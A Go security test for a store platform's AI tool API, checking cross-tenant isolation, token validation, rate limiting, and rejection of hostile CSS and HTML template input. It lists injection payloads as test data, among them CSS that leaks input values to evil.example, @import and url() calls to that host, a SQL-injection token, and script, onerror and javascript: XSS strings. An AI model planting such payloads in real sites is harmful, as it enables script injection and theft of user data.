package mcp

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/go-chi/chi/v5"
	"github.com/google/uuid"

	"coco/services/api/internal/auth"
	"coco/services/api/internal/catalog"
	"coco/services/api/internal/platform/testdb"
	"coco/services/api/internal/themes"
)

type countLimiter struct{ n, max int32 }

func (l *countLimiter) Allow(context.Context, string, int, time.Duration) (bool, int, time.Duration, error) {
	return atomic.AddInt32(&l.n, 1) <= l.max, 0, 0, nil
}

// One store's AI token can never read, change, publish or delete another store's page; every CSS
// and template trick is refused over plain HTTP; the limiter cuts a flood at 429.
func TestAIToolsAttacks(t *testing.T) {
	pool := testdb.Open(t)
	ctx := context.Background()
	newStore := func() (uuid.UUID, string) {
		s := "atk-" + uuid.NewString()[:8]
		u, err := auth.NewPGStore(pool).RegisterTenantAndOwner(ctx, "متجر "+s, s, "المالك", "", s+"@example.com", "hash")
		if err != nil {
			t.Fatal(err)
		}
		tok := "coco_ai_test_" + s
		if _, err := pool.Exec(ctx, `INSERT INTO ai_tool_tokens (tenant_id, name, token_hash, token_end) VALUES ($1, 'x', $2, 'test')`, u.TenantID, hashToken(tok)); err != nil {
			t.Fatal(err)
		}
		if _, err := pool.Exec(ctx, `UPDATE tenants SET paid_until = NOW() + INTERVAL '1 year', period_kind = 'paid' WHERE id = $1`, u.TenantID); err != nil {
			t.Fatal(err)
		}
		return u.TenantID, tok
	}
	a, tokA := newStore()
	_, tokB := newStore()
	designs := themes.NewDesigns(pool)
	lim := &countLimiter{max: 1 << 30}
	r := chi.NewRouter()
	NewServer(NewTokens(pool), designs, catalog.NewPGStore(pool), "cocoorders.com").WithLimiter(lim).Routes(r)
	call := func(tok, name string, args any) (int, map[string]any) {
		body, _ := json.Marshal(args)
		req := httptest.NewRequest(http.MethodPost, "/ai/tools/"+name, bytes.NewReader(body))
		req.Header.Set("Authorization", "Bearer "+tok)
		rec := httptest.NewRecorder()
		r.ServeHTTP(rec, req)
		var out map[string]any
		_ = json.Unmarshal(rec.Body.Bytes(), &out)
		return rec.Code, out
	}

	for _, tok := range []string{"", "Bearer", "coco_ai_", tokA + "x", strings.ToUpper(tokA), tokA[:len(tokA)-1], "' OR '1'='1"} {
		if code, _ := call(tok, "get_design", map[string]any{}); code != http.StatusUnauthorized {
			t.Errorf("token %q: %d", tok, code)
		}
	}

	p, err := designs.SavePage(ctx, a, "", themes.LandingInput{Slug: "sale", Title: "عرض", Body: "<p>secret-a</p>"})
	if err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"get_page", "publish_page", "discard_page_draft", "delete_page"} {
		code, out := call(tokB, name, map[string]any{"id": p.ID})
		if code == http.StatusOK || strings.Contains(asJSON(out), "secret-a") {
			t.Errorf("store B %s on store A's page: %d %v", name, code, out)
		}
	}
	if code, out := call(tokB, "save_page", map[string]any{"id": p.ID, "slug": "sale", "title": "x", "body": "<p>b</p>"}); code == http.StatusOK {
		t.Errorf("store B overwrote store A's page: %v", out)
	}
	if got, err := designs.Page(ctx, a, p.ID); err != nil || got.DraftBody != "<p>secret-a</p>" {
		t.Fatalf("store A's page changed: %+v %v", got, err)
	}

	section := "home"
	evilCSS := []string{
		"@import 'https://evil.example/x.css';",
		"@IMPORT url(/a.css);",
		"a{background:url(https://evil.example/a)}",
		"a{background:URL( 'https://evil.example/a' )}",
		"a{background:url(//evil.example/a)}",
		`a{background:\75 rl(https://evil.example/a)}`,
		`a{background:u\rl(https://evil.example/a)}`,
		`a{background:image-set("https://evil.example/a" 1x)}`,
		"a{background:url(javascript:alert(1))}",
		"a{background:url(data:text/html;base64,PHNjcmlwdD4=)}",
		"a{width:expression(alert(1))}",
		"a{behavior:url(/x.htc)}",
		"</style><script>alert(1)</script>",
		"input[value^=a]{background:url(https://evil.example/?a)}",
		strings.Repeat("a", themes.MaxStyle+1),
	}
	for _, css := range evilCSS {
		if code, out := call(tokA, "save_design", map[string]any{"style": css}); code == http.StatusOK {
			t.Errorf("css %.50q accepted: %v", css, out)
		}
	}
	evilTpl := []string{
		"<script>alert(1)</script>",
		"<img src=x onerror=alert(1)>",
		"<a href=\"javascript:alert(1)\">x</a>",
		"<iframe src=\"https://evil.example\"></iframe>",
		"<svg><script>alert(1)</script></svg>",
		"{% include 'x' %}",
		"<scr<script>ipt>alert(1)</script>",
	}
	for _, tpl := range evilTpl {
		code, _ := call(tokA, "save_design", map[string]any{"sections": map[string]string{section: tpl}})
		d, _ := designs.GetDraft(ctx, a)
		if code == http.StatusOK {
			// Saved: what reaches the customer must be cleaned.
			out := themes.Clean(d.Sections[section])
			for _, bad := range []string{"<script", "onerror", "javascript:", "<iframe"} {
				if strings.Contains(strings.ToLower(out), bad) {
					t.Errorf("template %q reaches the page as %q", tpl, out)
				}
			}
		}
	}

	lim.n, lim.max = 0, 3
	codes := []int{}
	for i := 0; i < 5; i++ {
		code, _ := call(tokA, "get_design", map[string]any{})
		codes = append(codes, code)
	}
	if codes[2] != http.StatusOK || codes[3] != http.StatusTooManyRequests || codes[4] != http.StatusTooManyRequests {
		t.Fatalf("limit: %v", codes)
	}
}
